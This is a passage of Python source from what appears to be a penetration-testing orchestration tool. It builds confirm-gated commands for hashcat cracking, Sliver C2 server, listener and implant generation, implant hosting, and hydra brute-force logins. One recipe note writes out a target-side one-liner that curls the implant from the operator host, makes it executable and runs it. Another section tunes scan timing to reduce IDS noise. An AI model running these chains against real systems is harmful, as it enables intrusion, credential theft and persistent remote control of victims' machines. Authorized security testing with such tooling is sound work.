    if " ".join(cmd.split()) in already:
        return []
    return [
        {
            "tool": "hashcat",
            "command": cmd,
            "gate": "confirm",
            "note": (
                f"Offline hashcat -m {cand['mode']} ({cand.get('label') or 'hash'}) "
                f"≤100k wordlist (CONFIRM; hydra stays for live auth)"
            ),
            "path": path,
            "vector": "hashcat_offline",
        }
    ][:limit]


def is_hashcat_intent(text: str) -> bool:
    """Operator asked to crack offline hashes with hashcat."""
    low = (text or "").strip().lower()
    if not low:
        return False
    if re.search(r"\b(?:use|try|run|do|crack)\s+hashcat\b", low):
        return True
    needles = (
        "use hashcat",
        "crack hashes",
        "crack hash",
        "hashcat crack",
        "offline crack",
        "gpu crack",
    )
    return any(n in low for n in needles)


def _parse_hashcat_cracked_line(output: str) -> list[str]:
    """Extract ``hash:plain`` style cracked secrets from hashcat stdout."""
    secrets: list[str] = []
    for line in (output or "").splitlines():
        text = line.strip()
        if not text or text.startswith("Session") or "Status" in text[:20]:
            continue
        # hash:plain (hash may contain $ so split from the right once on last colon
        # when line looks like crypt$hash:password — prefer last ':' after a hash token.
        if ":" in text and not text.lower().startswith(("the ", "hashcat", "cuda", "opencl")):
            # Skip progress lines like "Progress.........: 1/100"
            if re.match(r"(?i)^(progress|speed|time|recovered|guesses)\b", text):
                continue
            left, _, right = text.rpartition(":")
            plain = right.strip()
            if plain and left and not plain.startswith((".", "/")) and len(plain) < 128:
                if re.search(r"[\$\*]|^[0-9a-fA-F]{32}", left):
                    secrets.append(f"{left}:{plain}" if "$" in left or "*" in left else plain)
                elif plain.isalnum() or re.search(r"[A-Za-z0-9_!@#.-]", plain):
                    # ntlm hash:hash:plain forms sometimes appear as three fields
                    secrets.append(plain)
        m = re.search(r"(?i)cracked[:\s]+(\S+)", text)
        if m:
            secrets.append(m.group(1).strip())
    # Deduplicate
    out: list[str] = []
    for item in secrets:
        if item and item not in out:
            out.append(item)
    return out[:8]


# --- Sliver C2 (CONFIRM; replaces Metasploit for standing / post-ex utility) ---

_SLIVER_CMD_TIMEOUT = 600
_SLIVER_IMPLANT_DEFAULT = "/tmp/blazar-sliver-implant"
_SLIVER_MTLS_DEFAULT_PORT = "8888"


def resolve_sliver_client(*, environ: Mapping[str, str] | None = None) -> str | None:
    """Prefer ``BLAZAR_SLIVER_CLIENT`` then ``sliver-client`` on PATH."""
    env = environ if environ is not None else os.environ
    override = str(env.get("BLAZAR_SLIVER_CLIENT", "") or "").strip()
    if override:
        path = Path(override)
        if path.is_file() and os.access(path, os.X_OK):
            return str(path)
        found = shutil.which(override)
        if found:
            return found
    return shutil.which("sliver-client")


def resolve_sliver_server(*, environ: Mapping[str, str] | None = None) -> str | None:
    """Prefer ``BLAZAR_SLIVER_SERVER`` then ``sliver-server`` on PATH."""
    env = environ if environ is not None else os.environ
    override = str(env.get("BLAZAR_SLIVER_SERVER", "") or "").strip()
    if override:
        path = Path(override)
        if path.is_file() and os.access(path, os.X_OK):
            return str(path)
        found = shutil.which(override)
        if found:
            return found
    return shutil.which("sliver-server")


def sliver_client_configured(*, environ: Mapping[str, str] | None = None) -> bool:
    """True when ``~/.sliver-client/configs/*.cfg`` (or ``BLAZAR_SLIVER_CONFIG``) exists."""
    env = environ if environ is not None else os.environ
    override = str(env.get("BLAZAR_SLIVER_CONFIG", "") or "").strip()
    if override and Path(override).is_file():
        return True
    home = Path(str(env.get("HOME", "") or "").strip() or Path.home())
    cfg_dir = home / ".sliver-client" / "configs"
    if not cfg_dir.is_dir():
        return False
    return any(cfg_dir.glob("*.cfg"))


def sliver_listener_host_port(
    *,
    environ: Mapping[str, str] | None = None,
) -> tuple[str, str]:
    """Operator callback host/port for implants (``BLAZAR_LHOST`` / ``BLAZAR_SLIVER_LPORT``)."""
    env = environ if environ is not None else os.environ
    host = str(env.get("BLAZAR_LHOST", "") or "").strip()
    port = str(
        env.get("BLAZAR_SLIVER_LPORT", "") or env.get("BLAZAR_LPORT", "") or _SLIVER_MTLS_DEFAULT_PORT
    ).strip()
    if not port.isdigit():
        port = _SLIVER_MTLS_DEFAULT_PORT
    return host, port


def build_sliver_daemon() -> str:
    """CONFIRM ``sliver-server daemon`` (multiplayer C2 server)."""
    server = resolve_sliver_server() or "sliver-server"
    return f"{server} daemon"


def build_sliver_operator_config(
    *,
    lhost: str,
    name: str = "blazar",
    save_dir: str = "",
    environ: Mapping[str, str] | None = None,
) -> str:
    """CONFIRM generate operator client config for ``sliver-client``."""
    host = (lhost or "").strip()
    if not host or host in {"127.0.0.1", "localhost", "::1"}:
        return ""
    if any(ch in host for ch in (";", "|", "&", "`", "$", "\n", " ", "'", '"')):
        return ""
    op = re.sub(r"[^\w.-]", "", (name or "blazar").strip()) or "blazar"
    dest = (save_dir or "").strip() or str(Path.home() / ".sliver-client" / "configs")
    if any(ch in dest for ch in (";", "|", "&", "`", "$", "\n", "'", '"')):
        return ""
    server = resolve_sliver_server(environ=environ) or "sliver-server"
    return (
        f"{server} operator --name {shlex.quote(op)} "
        f"--lhost {shlex.quote(host)} --save {shlex.quote(dest)}"
    )


def build_sliver_client_script(
    lines: Sequence[str],
    *,
    environ: Mapping[str, str] | None = None,
) -> str:
    """Pipe Sliver REPL commands into ``sliver-client`` (non-interactive).

    Uses ``printf '%s\\n' … | sliver-client`` so the shell argv has no raw
    newlines (``_parse_pipeline`` rejects multiline commands).
    """
    client = resolve_sliver_client(environ=environ) or "sliver-client"
    cleaned: list[str] = []
    for line in lines:
        text = " ".join(str(line or "").split())
        if not text:
            continue
        if any(ch in text for ch in (";", "|", "&", "`", "$(", "\n")):
            return ""
        cleaned.append(text)
    if not cleaned:
        return ""
    # Trailing exit closes the REPL after the scripted commands.
    args = " ".join(shlex.quote(line) for line in [*cleaned, "exit"])
    return f"printf '%s\\n' {args} | {client}"


def build_sliver_mtls_listener(
    *,
    lport: str = "",
    environ: Mapping[str, str] | None = None,
) -> str:
    """CONFIRM start mTLS C2 listener on the Sliver server (via client)."""
    _host, port = sliver_listener_host_port(environ=environ)
    p = (lport or port or _SLIVER_MTLS_DEFAULT_PORT).strip()
    if not p.isdigit():
        return ""
    return build_sliver_client_script(
        [f"mtls --lport {p}"],
        environ=environ,
    )


def build_sliver_generate(
    *,
    lhost: str = "",
    lport: str = "",
    os_name: str = "linux",
    arch: str = "amd64",
    save_path: str = "",
    environ: Mapping[str, str] | None = None,
) -> str:
    """CONFIRM generate a unique mTLS implant saved under ``/tmp``."""
    env = environ if environ is not None else os.environ
    host, port = sliver_listener_host_port(environ=env)
    host = (lhost or host).strip()
    port = (lport or port).strip()
    if not host or host in {"127.0.0.1", "localhost", "::1"}:
        return ""
    if not port.isdigit():
        return ""
    if any(ch in host for ch in (";", "|", "&", "`", "$", "\n", " ", "'", '"')):
        return ""
    os_n = re.sub(r"[^\w]", "", (os_name or "linux").lower()) or "linux"
    arch_n = re.sub(r"[^\w]", "", (arch or "amd64").lower()) or "amd64"
    if os_n not in {"linux", "windows", "darwin"}:
        os_n = "linux"
    if arch_n not in {"amd64", "arm64", "386"}:
        arch_n = "amd64"
    save = (save_path or _SLIVER_IMPLANT_DEFAULT).strip() or _SLIVER_IMPLANT_DEFAULT
    if any(ch in save for ch in (";", "|", "&", "`", "$", "\n", "'", '"', " ")):
        return ""
    fmt = "exe" if os_n == "windows" else "elf"
    return build_sliver_client_script(
        [
            f"generate --mtls {host}:{port} --os {os_n} --arch {arch_n} "
            f"--format {fmt} --save {save} --name blazar"
        ],
        environ=env,
    )


def build_sliver_sessions(*, environ: Mapping[str, str] | None = None) -> str:
    """CONFIRM list active Sliver sessions (callback check)."""
    return build_sliver_client_script(["sessions"], environ=environ)


def build_sliver_deploy_hint(
    implant_path: str,
    *,
    lhost: str = "",
    http_port: str = "8000",
    environ: Mapping[str, str] | None = None,
) -> str:
    """CONFIRM local HTTP host of implant for target pull (python http.server).

    Operator serves the implant; target downloads via webshell/CMDi (separate).
    """
    path = (implant_path or "").strip() or _SLIVER_IMPLANT_DEFAULT
    if not Path(path).name or ".." in path:
        return ""
    if any(ch in path for ch in (";", "|", "&", "`", "$", "\n", "'", '"')):
        return ""
    env = environ if environ is not None else os.environ
    host = (lhost or env.get("BLAZAR_LHOST", "") or "").strip()
    port = (http_port or "8000").strip()
    if not port.isdigit():
        port = "8000"
    # Serve parent dir so target can curl http://LHOST:PORT/blazar-sliver-implant
    parent = str(Path(path).resolve().parent)
    return f"python3 -m http.server {port} --bind 0.0.0.0 --directory {shlex.quote(parent)}"


def sliver_recipes(
    state: SessionState,
    *,
    approved_targets: Iterable[str],
    limit: int = 5,
    environ: Mapping[str, str] | None = None,
) -> list[dict[str, str]]:
    """CONFIRM Sliver daemon → operator cfg → mTLS → generate → sessions.

    Preferred post-ex / standing utility (replaces Metasploit recipes).
    """
    env = environ if environ is not None else os.environ
    has_client = bool(resolve_sliver_client(environ=env))
    has_server = bool(resolve_sliver_server(environ=env))
    if not has_client and not has_server:
        return []
    _ = approved_targets
    tags = _finding_tags(state)
    already = {" ".join(c.split()) for c in state.executed_commands}
    recipes: list[dict[str, str]] = []

    def add(tool: str, command: str, note: str, *, vector: str) -> None:
        key = " ".join((command or "").split())
        if not key or key in already:
            return
        if any(item.get("command") == command for item in recipes):
            return
        recipes.append(
            {
                "tool": tool,
                "command": command,
                "gate": "confirm",
                "note": note,
                "path": "",
                "vector": vector,
            }
        )

    lhost, lport = sliver_listener_host_port(environ=env)

    if has_server and "sliver_daemon_ok" not in tags:
        add(
            "sliver-server",
            build_sliver_daemon(),
            "Sliver server daemon (CONFIRM; keep running for C2)",
            vector="sliver_daemon",
        )

    if has_server and not sliver_client_configured(environ=env) and lhost:
        cfg = build_sliver_operator_config(lhost=lhost, environ=env)
        if cfg:
            add(
                "sliver-server",
                cfg,
                f"Sliver operator config for client (CONFIRM; lhost={lhost})",
                vector="sliver_operator",
            )

    if has_client and sliver_client_configured(environ=env):
        if "sliver_listener" not in tags:
            mtls = build_sliver_mtls_listener(lport=lport, environ=env)
            if mtls:
                add(
                    "sliver-client",
                    mtls,
                    f"Sliver mTLS listener :{lport} (CONFIRM)",
                    vector="sliver_listener",
                )
        if "sliver_implant" not in tags and lhost:
            gen = build_sliver_generate(lhost=lhost, lport=lport, environ=env)
            if gen:
                add(
                    "sliver-client",
                    gen,
                    f"Generate Sliver implant → {_SLIVER_IMPLANT_DEFAULT} (CONFIRM; may compile)",
                    vector="sliver_generate",
                )
        implant_note = _finding_note(state, "sliver_implant") or ""
        implant_path = _SLIVER_IMPLANT_DEFAULT
        path_m = re.search(r"path=(\S+)", implant_note)
        if path_m:
            implant_path = path_m.group(1)
        if "sliver_implant" in tags and "sliver_http_serve" not in tags and lhost:
            serve = build_sliver_deploy_hint(implant_path, lhost=lhost, environ=env)
            if serve:
                add(
                    "python3",
                    serve,
                    (
                        f"Host implant for target pull (CONFIRM). "
                        f"On target (webshell/CMDi): "
                        f"curl -o /tmp/b http://{lhost}:8000/{Path(implant_path).name} "
                        f"&& chmod +x /tmp/b && /tmp/b"
                    ),
                    vector="sliver_http_serve",
                )
        if "sliver_implant" in tags and "sliver_session" not in tags:
            sess = build_sliver_sessions(environ=env)
            if sess:
                add(
                    "sliver-client",
                    sess,
                    "List Sliver sessions / callbacks (CONFIRM)",
                    vector="sliver_sessions",
                )

    return recipes[:limit]


def is_sliver_intent(text: str) -> bool:
    """Operator asked for Sliver C2 (also accepts legacy ``use msf`` aliases)."""
    low = (text or "").strip().lower()
    if not low:
        return False
    if re.search(
        r"\b(?:use|try|run|do|fire|exploit|start)\s+"
        r"(?:sliver|msf|metasploit|msfconsole)\b",
        low,
    ):
        return True
    needles = (
        "use sliver",
        "sliver c2",
        "sliver implant",
        "sliver listener",
        "sliver session",
        "generate implant",
        "use msf",
        "use metasploit",
        "msfconsole",
        "metasploit search",
        "msf search",
        "msf exploit",
        "run metasploit",
    )
    return any(n in low for n in needles)


# Back-compat aliases (Metasploit intents now route to Sliver).
def is_msf_intent(text: str) -> bool:
    """Deprecated alias — Metasploit intents map to Sliver."""
    return is_sliver_intent(text)


def msf_recipes(
    state: SessionState,
    *,
    approved_targets: Iterable[str],
    limit: int = 4,
) -> list[dict[str, str]]:
    """Deprecated alias — returns Sliver recipes instead of Metasploit."""
    return sliver_recipes(state, approved_targets=approved_targets, limit=limit)


def _parse_sliver_sessions(output: str) -> list[str]:
    """Extract session ids/names from ``sessions`` table output."""
    found: list[str] = []
    for line in (output or "").splitlines():
        # Typical: id  name  transport  remote …  or "Session ID: …"
        m = re.search(
            r"(?i)(?:session(?:\s+id)?[=:\s]+|^\s*)([a-f0-9-]{6,}|[a-z][a-z0-9_-]{2,})\b",
            line.strip(),
        )
        if not m:
            continue
        token = m.group(1)
        if token.lower() in {"session", "name", "id", "transport", "remote", "local"}:
            continue
        if token not in found:
            found.append(token)
        if len(found) >= 8:
            break
    return found


def _parse_sliver_implant_path(output: str, command: str = "") -> str:
    """Best-effort implant save path from generate output or argv."""
    m = re.search(r"(?i)(?:implant|binary|saved|wrote)[^\n]{0,40}?(/[^\s'\"]+)", output or "")
    if m:
        return m.group(1).strip()
    m = re.search(r"--save\s+(\S+)", command or "")
    if m:
        return m.group(1).strip()
    return _SLIVER_IMPLANT_DEFAULT


# --- R6 footprint / IDS ops (assess + quiet profile; not active evasion) ---

_FOOTPRINT_PROFILES = frozenset({"normal", "quiet", "paranoid"})
_FOOTPRINT_NOISE_TOOLS = frozenset(
    {
        "nuclei",
        "gobuster",
        "feroxbuster",
        "hydra",
        "nikto",
        "sqlmap",
        "zaproxy",
        "zap.sh",
        "wpscan",
        "blazar-attack",
    }
)
_NMAP_TIMING_RE = re.compile(r"(?i)(?:^|\s)-T[0-5]\b")


def normalize_footprint_profile(value: str | None) -> str:
    """Return ``normal`` / ``quiet`` / ``paranoid``; unknown → ``normal``."""
    raw = str(value or "").strip().lower()
    if raw in _FOOTPRINT_PROFILES:
        return raw
    return "normal"


def footprint_profile_from_env(
    *,
    environ: Mapping[str, str] | None = None,
) -> str:
    """Seed profile from ``BLAZAR_FOOTPRINT_PROFILE`` (default ``normal``)."""
    env = environ if environ is not None else os.environ
    return normalize_footprint_profile(env.get("BLAZAR_FOOTPRINT_PROFILE", "normal"))


def resolved_footprint_profile(
    state: SessionState | None = None,
    *,
    environ: Mapping[str, str] | None = None,
    profile: str | None = None,
) -> str:
    """Explicit profile > session.footprint_profile > env seed."""
    if profile is not None and str(profile).strip():
        return normalize_footprint_profile(profile)
    if state is not None:
        current = normalize_footprint_profile(
            getattr(state, "footprint_profile", None) or "normal"
        )
        # Fresh sessions default to normal; honor env only when still at default
        # and env asks for quieter (operator can still override via apply).
        if current == "normal":
            seeded = footprint_profile_from_env(environ=environ)
            if seeded != "normal":
                return seeded
        return current
    return footprint_profile_from_env(environ=environ)


def nmap_timing_flag(
    state: SessionState | None = None,
    *,
    environ: Mapping[str, str] | None = None,
    profile: str | None = None,
) -> str:
    """nmap ``-T3`` / ``-T2`` / ``-T1`` for the resolved footprint profile."""
    resolved = resolved_footprint_profile(state, environ=environ, profile=profile)
    if resolved == "paranoid":
        return "-T1"
    if resolved == "quiet":
        return "-T2"
    return "-T3"


def apply_nmap_timing(
    command: str,
    state: SessionState | None = None,
    *,
    environ: Mapping[str, str] | None = None,
    profile: str | None = None,
) -> str:
    """Rewrite ``-T0``…``-T5`` in an nmap argv to the session footprint timing."""
    text = (command or "").strip()
    if not text:
        return text
    if command_binary(text) != "nmap":
        return text
    flag = nmap_timing_flag(state, environ=environ, profile=profile)
    if _NMAP_TIMING_RE.search(text):
        return _NMAP_TIMING_RE.sub(f" {flag}", text, count=1).replace("  ", " ").strip()
    # Insert after -Pn if present, else after binary.
    if re.search(r"(?i)(?:^|\s)-Pn\b", text):
        return re.sub(r"(?i)((?:^|\s)-Pn)\b", rf"\1 {flag}", text, count=1)
    parts = text.split(None, 1)
    if len(parts) == 1:
        return f"{parts[0]} {flag}"
    return f"{parts[0]} {flag} {parts[1]}"


def footprint_inter_command_delay_s(
    state: SessionState | None = None,
    *,
    environ: Mapping[str, str] | None = None,
    profile: str | None = None,
) -> float:
    """Seconds to sleep before the next tool run (0 / 0.5 / 1.5).

    Override with ``BLAZAR_FOOTPRINT_DELAY`` (float seconds, including ``0``).
    """
    env = environ if environ is not None else os.environ
    raw = str(env.get("BLAZAR_FOOTPRINT_DELAY", "")).strip()
    if raw:
        try:
            return max(0.0, float(raw))
        except ValueError:
            pass
    resolved = resolved_footprint_profile(state, environ=environ, profile=profile)
    if resolved == "paranoid":
        return 1.5
    if resolved == "quiet":
        return 0.5
    return 0.0


def maybe_sleep_footprint_delay(
    state: SessionState | None = None,
    *,
    environ: Mapping[str, str] | None = None,
) -> float:
    """Sleep for footprint inter-command delay; return seconds slept."""
    delay = footprint_inter_command_delay_s(state, environ=environ)
    if delay > 0:
        time.sleep(delay)
    return delay


def is_footprint_intent(text: str) -> bool:
    """Operator asked for footprint / IDS noise assess or quiet profile (R6)."""
    low = (text or "").strip().lower()
    if not low:
        return False
    if re.search(
        r"\b(?:use|try|run|do|check|assess|enable|apply)\s+"
        r"(?:footprint|ids|quiet\s+scan|paranoid\s+scan)\b",
        low,
    ):
        return True
    needles = (
        "use footprint",
        "use ids",
        "footprint check",
        "footprint assess",
        "ids footprint",
        "footprint profile",
        "quiet scan",
        "paranoid scan",
        "reduce footprint",
        "lower footprint",
        "scan quieter",
        "quieter scan",
        "ids check",
        "footprint ops",
    )
    return any(n in low for n in needles)


def parse_footprint_profile_request(text: str) -> str | None:
    """Extract ``quiet`` / ``paranoid`` / ``normal`` from operator text, else None."""
    low = (text or "").strip().lower()
    if not low:
        return None
    if re.search(r"\bparanoid\b", low):
        return "paranoid"
    if re.search(r"\b(?:quiet|quieter|stealth|low[- ]noise)\b", low):
        return "quiet"
    if re.search(r"\b(?:normal|default|loud)\s+profile\b", low) or re.search(
        r"\bprofile\s+normal\b", low
    ):
        return "normal"
    return None


def _footprint_noise_level(
    state: SessionState,
    *,
    anon_ok: bool,
    remote: bool,
) -> str:
    """Heuristic low/medium/high engagement noise label (not IDS evasion proof)."""
    cmds = list(state.executed_commands or [])
    gated = list(state.proposed_gated or [])
    aggressive = 0
    for cmd in cmds:
        binary = command_binary(cmd)
        if binary in _FOOTPRINT_NOISE_TOOLS:
            aggressive += 1
        if binary == "nmap" and re.search(r"(?i)-T[45]\b", cmd):
            aggressive += 1
    for tool in gated:
        if str(tool).strip().lower() in _FOOTPRINT_NOISE_TOOLS:
            aggressive += 1
    score = aggressive + max(0, len(cmds) // 8)
    if remote and not anon_ok:
        score += 2
    profile = normalize_footprint_profile(getattr(state, "footprint_profile", "normal"))
    if profile == "normal" and score >= 2:
        score += 1
    if score >= 6:
        return "high"
    if score >= 3:
        return "medium"
    return "low"


def assess_footprint(
    state: SessionState,
    approved_targets: Iterable[str] | None = None,
    *,
    environ: Mapping[str, str] | None = None,
    anonsurf_output: str | None = None,
    vpn_ifaces: Sequence[str] | None = None,
    check_anonsurf: bool = True,
    check_vpn_ifaces: bool = True,
) -> list[dict[str, Any]]:
    """Stamp footprint_* findings from session + anon signals (no target traffic).

    Never claims IDS was evaded — labels noise / anon posture only.
    """
    approved = [str(t).strip() for t in (approved_targets or ()) if str(t).strip()]
    env = environ if environ is not None else os.environ
    remote = has_remote_approved_target(approved)
    signals = detect_anon_signals(
        environ=env,
        anonsurf_output=anonsurf_output,
        vpn_ifaces=vpn_ifaces,
        check_anonsurf=check_anonsurf,
        check_vpn_ifaces=check_vpn_ifaces,
    )
    anon_ok = bool(signals) or not remote
    if remote and not require_anon_env_enabled(env):
        anon_note = "REQUIRE_ANON=0 — anon guard disabled by operator"
    elif not remote:
        anon_note = "localhost / loopback scope — anon not required"
    elif signals:
        anon_note = "anon signals: " + "; ".join(signals[:6])
    else:
        anon_note = "no anon/VPN/proxy signals — remote engagement may be clearnet-noisy"

    profile = resolved_footprint_profile(state, environ=env)
    timing = nmap_timing_flag(state, environ=env, profile=profile)
    delay = footprint_inter_command_delay_s(state, environ=env, profile=profile)
    noise = _footprint_noise_level(state, anon_ok=anon_ok, remote=remote)
    cmd_n = len(state.executed_commands or [])
    gated_n = len(state.proposed_gated or [])

    stamped: list[dict[str, Any]] = []

    def _stamp(tag: str, note: str) -> None:
        upsert_finding(state, tag=tag, source="footprint", note=note)
        stamped.append({"tag": tag, "note": note})

    _stamp(
        "footprint_assessed",
        (
            f"profile={profile} nmap_timing={timing} delay_s={delay:g} "
            f"executed={cmd_n} gated_tools={gated_n} remote={remote} "
            f"(assess only — not IDS evasion proof)"
        ),
    )
    _stamp("footprint_anon", anon_note)
    _stamp(
        "footprint_noise",
        (
            f"level={noise} heuristic from executed/gated aggressive tools + anon; "
            "label only — never claim IDS evaded"
        ),
    )
    return stamped


def apply_footprint_profile(
    state: SessionState,
    profile: str,
    *,
    environ: Mapping[str, str] | None = None,
) -> str:
    """Set session footprint profile; stamp ``footprint_quiet_applied`` when quieter."""
    resolved = normalize_footprint_profile(profile)
    state.footprint_profile = resolved
    timing = nmap_timing_flag(state, environ=environ, profile=resolved)
    delay = footprint_inter_command_delay_s(state, environ=environ, profile=resolved)
    note = f"profile={resolved} nmap_timing={timing} delay_s={delay:g}"
    if resolved in {"quiet", "paranoid"}:
        upsert_finding(
            state,
            tag="footprint_quiet_applied",
            source="footprint",
            note=note,
        )
    else:
        # Returning to normal — keep assessment tags; note profile reset.
        upsert_finding(
            state,
            tag="footprint_assessed",
            source="footprint",
            note=f"{note} (reset to normal)",
        )
    return note


def format_footprint_briefing(state: SessionState) -> str:
    """Operator-facing sitrep lines after assess / apply."""
    lines: list[str] = ["[Footprint R6]"]
    for tag in (
        "footprint_assessed",
        "footprint_anon",
        "footprint_noise",
        "footprint_quiet_applied",
    ):
        note = _finding_note(state, tag)
        if note:
            lines.append(f"  {tag}: {note}")
    profile = normalize_footprint_profile(
        getattr(state, "footprint_profile", None) or "normal"
    )
    lines.append(
        f"  active_profile={profile} timing={nmap_timing_flag(state)} "
        f"delay_s={footprint_inter_command_delay_s(state):g}"
    )
    lines.append(
        "  Tip: `use footprint quiet` or `use footprint paranoid` (CONFIRM) "
        "throttles subsequent nmap; never claims IDS evasion."
    )
    return "\n".join(lines)


def resolve_default_creds_hydra_wordlists(
    state: SessionState | None = None,
    *,
    environ: Mapping[str, str] | None = None,
) -> tuple[str, str] | None:
    """N61: prefer product-matched DefaultCreds lists (≤100k) when fingerprint hit.

    Returns ``(users, passes)`` or None → caller falls back to generic hydra lists.
    """
    if state is None:
        return None
    try:
        from blazar_core.default_creds import (
            export_hydra_wordlists,
            match_products_from_blob,
            session_fingerprint_text,
        )
    except Exception:  # noqa: BLE001
        return None
    products = match_products_from_blob(session_fingerprint_text(state))
    if not products:
        return None
    exported = export_hydra_wordlists(
        products[0],
        environ=environ,
        ensure_cap_fn=ensure_hydra_wordlist_cap,
    )
    if not exported:
        return None
    users, passes, _n = exported
    return users, passes


def build_hydra_http_post_form(
    host: str,
    login_path: str,
    *,
    port: str = "",
    users: str | None = None,
    passes: str | None = None,
    state: SessionState | None = None,
) -> str:
    """CONFIRM-only hydra http-post-form recipe template for a known login path.

    Optional ``users``/``passes`` override lists; when omitted and ``state`` has
    an N61 DefaultCreds fingerprint hit, prefer product-capped lists (≤100k).
    """
    path = _normalize_content_path(login_path) or "/login"
    if not path.startswith("/"):
        path = "/" + path
    if not (users and passes):
        product_lists = resolve_default_creds_hydra_wordlists(state)
        if product_lists:
            users, passes = product_lists
        else:
            users, passes = resolve_hydra_wordlists()
    form = f"{path}:username=^USER^&password=^PASS^:F=invalid"
    port_flag = f" -s {port}" if port and port.isdigit() and port not in {"80", "443"} else ""
    # -I skips hydra.restore abort wait so the 60s budget is not wasted.
    return (
        f"hydra -I -L {users} -P {passes} -t 4 -w {_HYDRA_WAIT_SECS} -f{port_flag} {host} "
        f'http-post-form "{form}"'
    )


def build_hydra_http_basic(
    host: str,
    auth_path: str,
    *,
    use_https: bool = True,
    port: str = "",
    users: str | None = None,
    passes: str | None = None,
    state: SessionState | None = None,
) -> str:
    """CONFIRM-only hydra http(s)-get Basic-auth recipe for a known protected path.

    Optional ``users``/``passes`` override; N61 DefaultCreds product lists when
    ``state`` fingerprint matches (≤100k cap).
    """
    path = _normalize_content_path(auth_path) or "/"
    if not path.startswith("/"):
        path = "/" + path
    if not (users and passes):
        product_lists = resolve_default_creds_hydra_wordlists(state)
        if product_lists:
            users, passes = product_lists
        else:
            users, passes = resolve_hydra_wordlists()
    module = "https-get" if use_https else "http-get"
    port_flag = f" -s {port}" if port and port.isdigit() and port not in {"80", "443"} else ""
    # -I skips hydra.restore abort wait so the 60s budget is not wasted.
    return (
        f"hydra -I -L {users} -P {passes} -t 4 -w {_HYDRA_WAIT_SECS} -f{port_flag} {host} "
        f'{module} "{path}"'
    )


def ensure_hydra_wordlist_cap(
    path: str,
    *,
    max_lines: int = _HYDRA_PASS_LINE_CAP,
) -> str:
    """Return ``path``, or a sibling capped copy with at most ``max_lines`` lines (R2)."""
    src = Path(path)
    if not src.is_file() or max_lines <= 0:
        return path
    count = 0
    try:
        with src.open("r", encoding="utf-8", errors="ignore") as handle:
            for _ in handle:
                count += 1
                if count > max_lines:
                    break
    except OSError:
        return path
    if count <= max_lines:
        return str(src)
    dest = src.parent / f".blazar-{src.name}-top{max_lines}"
    try:
        need_write = not dest.is_file() or dest.stat().st_size == 0
        if need_write:
            with src.open("r", encoding="utf-8", errors="ignore") as fin, dest.open(
                "w", encoding="utf-8"
            ) as fout:
                for index, line in enumerate(fin):
                    if index >= max_lines:
                        break
                    fout.write(line)
        return str(dest)
    except OSError:
        return path


def resolve_hydra_wordlists(
    *,
    environ: Mapping[str, str] | None = None,
) -> tuple[str, str]:
    """Pick small default hydra user/pass lists; env overrides capped at 100k lines.

    Env overrides: ``HYDRA_USER_WORDLIST``, ``HYDRA_PASS_WORDLIST``.
    Full rockyou is never a silent default (R2 / N72).
    """
    env = environ if environ is not None else os.environ
    user_override = str(env.get("HYDRA_USER_WORDLIST", "")).strip()
    pass_override = str(env.get("HYDRA_PASS_WORDLIST", "")).strip()
    users = user_override if user_override and Path(user_override).is_file() else ""
    passes = pass_override if pass_override and Path(pass_override).is_file() else ""
    if not users:
        for candidate in _HYDRA_USER_CANDIDATES:
            if Path(candidate).is_file():
                users = candidate
                break
    if not passes:
        for candidate in _HYDRA_PASS_CANDIDATES:
            if Path(candidate).is_file():
                passes = candidate
                break
    if not users:
        users = _HYDRA_USER_CANDIDATES[0]
    if not passes:
        passes = _HYDRA_PASS_CANDIDATES[0]
    users = ensure_hydra_wordlist_cap(users)
    passes = ensure_hydra_wordlist_cap(passes)
    return users, passes


def _command_mentions_sliver(command: str) -> bool:
    """True when argv/pipeline includes Sliver (incl. ``printf | sliver-client``)."""
    low = (command or "").lower()
    return "sliver-client" in low or "sliver-server" in low


def _http_dead_budget_enabled() -> bool:
    """True when bridge/session marked HTTP as hung (env set for this process)."""
    return str(os.environ.get("BLAZAR_HTTP_DEAD", "")).strip().lower() in {
        "1",
        "true",
        "yes",
        "on",
    }


def command_timeout(command: str, *, default: int | None = None) -> int:
    """Per-tool execution budget. Hydra stays short so Stage 2 reaches the card."""
    binary = command_binary(command)
    if binary == "hydra":
        raw = str(os.environ.get("HYDRA_TIMEOUT", "")).strip()
        if raw.isdigit():
            return max(15, int(raw))
        return _HYDRA_CMD_TIMEOUT
    if binary == "sqlmap":
        raw = str(os.environ.get("SQLMAP_TIMEOUT", "")).strip()
        if raw.isdigit():
            return max(60, int(raw))
        budget = _SQLMAP_CMD_TIMEOUT
        if _http_dead_budget_enabled():
            return min(budget, _HTTP_UNREACHABLE_CMD_TIMEOUT)
        return budget
    if binary in {"zaproxy", "zap.sh", "zap-baseline.py"} or binary.endswith("zap.sh"):
        raw = str(os.environ.get("ZAP_TIMEOUT", "")).strip()
        if raw.isdigit():
            return max(120, int(raw))
        budget = _ZAP_CMD_TIMEOUT
        if _http_dead_budget_enabled():
            return min(budget, _HTTP_UNREACHABLE_CMD_TIMEOUT)
        return budget
    if binary == "wpscan":
        raw = str(os.environ.get("WPSCAN_TIMEOUT", "")).strip()
        if raw.isdigit():
            return max(60, int(raw))
        budget = max(_DEFAULT_CMD_TIMEOUT, 300)
        if _http_dead_budget_enabled():
            return min(budget, _HTTP_UNREACHABLE_CMD_TIMEOUT)
        return budget
    if binary == "hashcat":
        raw = str(os.environ.get("HASHCAT_TIMEOUT", "")).strip()
        if raw.isdigit():
            return max(60, int(raw))
        return _HASHCAT_OFFLINE_TIMEOUT
    if binary in {"sliver-client", "sliver-server"} or _command_mentions_sliver(command):
        raw = str(os.environ.get("SLIVER_TIMEOUT", "")).strip()
        if raw.isdigit():
            return max(60, int(raw))
        return _SLIVER_CMD_TIMEOUT
    if binary == "msfconsole":
        # Legacy; prefer Sliver. Keep a generous timeout if operator still runs MSF.
        raw = str(os.environ.get("MSF_TIMEOUT", "")).strip()
        if raw.isdigit():
            return max(60, int(raw))
        return _SLIVER_CMD_TIMEOUT
    if binary in {"python", "python3"} and "http.server" in (command or ""):
        # Implant staging HTTP — keep short so CONFIRM walk continues.
        return max(_DEFAULT_CMD_TIMEOUT, 120)
    base = _DEFAULT_CMD_TIMEOUT if default is None else default
    http_tools = {
        "gobuster",
        "feroxbuster",
        "nikto",
        "nuclei",
        "sslscan",
        "testssl.sh",
        "testssl",
        "blazar-probe",
        "blazar-attack",
        "blazar-egress",
        "anonsurf",
        "blazar-headers",
        "curl",
        "whatweb",
    }
    if binary in http_tools:
        raw = str(os.environ.get("GATED_TIMEOUT", "")).strip()
        if raw.isdigit():
            budget = max(30, int(raw))
        else:
            budget = base
        # Fail-fast when recon already proved HTTP hung (TCP open, 0 bytes).
